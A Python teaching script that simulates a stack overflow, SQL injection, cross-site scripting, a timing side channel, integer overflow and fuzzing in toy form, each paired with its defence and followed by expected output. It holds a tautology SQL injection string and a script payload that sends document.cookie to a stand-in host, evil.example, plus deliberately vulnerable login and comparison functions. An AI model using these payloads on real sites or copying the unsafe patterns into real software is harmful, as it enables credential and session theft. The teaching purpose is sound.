import hmac, html, random, sqlite3, struct

rng = random.Random(5)
# 1. A stack frame as bytes: a 16-byte buffer, an 8-byte canary, then the saved return address.
#    An unchecked copy (like C's strcpy) of attacker input runs past the buffer and overwrites the return address.
def call(user_input, canary_on):
    canary = rng.getrandbits(64) if canary_on else 0
    frame = bytearray(16) + bytearray(struct.pack("<Q", canary)) + bytearray(struct.pack("<Q", 0x401000))   # return to caller
    frame[0:len(user_input)] = user_input                       # no bounds check
    del frame[32:]                                              # (keep the frame its real size)
    if canary_on and struct.unpack("<Q", frame[16:24])[0] != canary: return "stack smashing detected, process aborted"
    ret = struct.unpack("<Q", frame[24:32])[0]
    return "returns normally" if ret == 0x401000 else f"returns to attacker's address {ret:#x}"
exploit = b"A" * 16 + b"B" * 8 + struct.pack("<Q", 0xdeadbeef)
print("short input:", call(b"hello", False))
print("overflowing input, no canary:", call(exploit, False))
print("overflowing input, with a canary:", call(exploit, True))
# ASLR: with k bits of randomness in where code is loaded, a guessed address is right with probability 2^-k.
for k in [8, 16, 28]:
    print(f"ASLR with {k} bits of entropy: one blind guess succeeds with probability {2 ** -k:.1e}")

# 2. SQL injection: building a query by pasting in user input lets the input rewrite the query.
db = sqlite3.connect(":memory:")
db.execute("create table users (name text, password text)")
db.executemany("insert into users values (?, ?)", [("alice", "s3cret"), ("bob", "hunter2")])
def login_unsafe(name, pw):
    return db.execute(f"select name from users where name = '{name}' and password = '{pw}'").fetchall()
def login_safe(name, pw):
    return db.execute("select name from users where name = ? and password = ?", (name, pw)).fetchall()
evil = "' or '1'='1"
print("string-built query, password", repr(evil), "->", login_unsafe("alice", evil))
print("parameterised query, same input ->", login_safe("alice", evil))

# 3. Cross-site scripting: user text placed into HTML must be escaped for that context.
comment = '<script>fetch("https://evil.example/?c=" + document.cookie)</script>'
print("unescaped:", f"<p>{comment}</p>"[:40], "...")
print("escaped:  ", f"<p>{html.escape(comment)}</p>"[:52], "...")

# 4. A timing side channel: comparing a guess byte by byte and stopping at the first mismatch leaks how many
#    leading bytes are right. We count comparison steps (a stand-in for time) and recover a 16-byte secret.
secret = bytes(rng.randrange(256) for _ in range(16))
def leaky_equal(a, b):
    steps = 0
    for x, y in zip(a, b):
        steps += 1
        if x != y: return False, steps
    return True, steps
known, queries = b"", 0
for pos in range(16):
    for v in range(256):
        guess = known + bytes([v]) + bytes(15 - pos); queries += 1
        ok, steps = leaky_equal(guess, secret)
        if ok or steps > pos + 1: known += bytes([v]); break
print(f"timing attack recovered the secret: {known == secret} using {queries:,} queries (brute force: 256^16 = {256 ** 16:.1e})")
print("constant-time comparison (hmac.compare_digest) of a wrong guess:", hmac.compare_digest(b"x" * 16, secret))

# 5. Integer overflow: a 32-bit size computation wraps, so a huge request allocates a tiny buffer.
count = 2 ** 30 + 1
size32 = (count * 4) % 2 ** 32
print(f"allocating {count:,} 4-byte items: 32-bit size = {size32} bytes, then writing {count * 4:,} bytes overflows it")

# 6. Fuzzing: random inputs find a crash in a small parser with a bug on one rare path.
def parse(data):
    if len(data) < 4 or data[0] != 0x89: return "rejected"
    length = data[1]
    body = data[2:2 + length]
    if data[2] == 0xFF and length > len(body): raise IndexError("read past end of buffer")
    return "ok"
tries = 0
while True:
    tries += 1
    data = bytes(rng.randrange(256) for _ in range(rng.randrange(1, 12)))
    try: parse(data)
    except IndexError as ex: print(f"fuzzer crashed the parser after {tries:,} random inputs: {ex} on {data.hex()}"); break

# short input: returns normally
# overflowing input, no canary: returns to attacker's address 0xdeadbeef
# overflowing input, with a canary: stack smashing detected, process aborted
# ASLR with 8 bits of entropy: one blind guess succeeds with probability 3.9e-03
# ASLR with 16 bits of entropy: one blind guess succeeds with probability 1.5e-05
# ASLR with 28 bits of entropy: one blind guess succeeds with probability 3.7e-09
# string-built query, password "' or '1'='1" -> [('alice',), ('bob',)]
# parameterised query, same input -> []
# unescaped: <p><script>fetch("https://evil.example/? ...
# escaped:   <p>&lt;script&gt;fetch(&quot;https://evil.example/?c ...
# timing attack recovered the secret: True using 1,994 queries (brute force: 256^16 = 3.4e+38)
# constant-time comparison (hmac.compare_digest) of a wrong guess: False
# allocating 1,073,741,825 4-byte items: 32-bit size = 4 bytes, then writing 4,294,967,300 bytes overflows it
# fuzzer crashed the parser after 54,378 random inputs: read past end of buffer on 8998ff314588a1
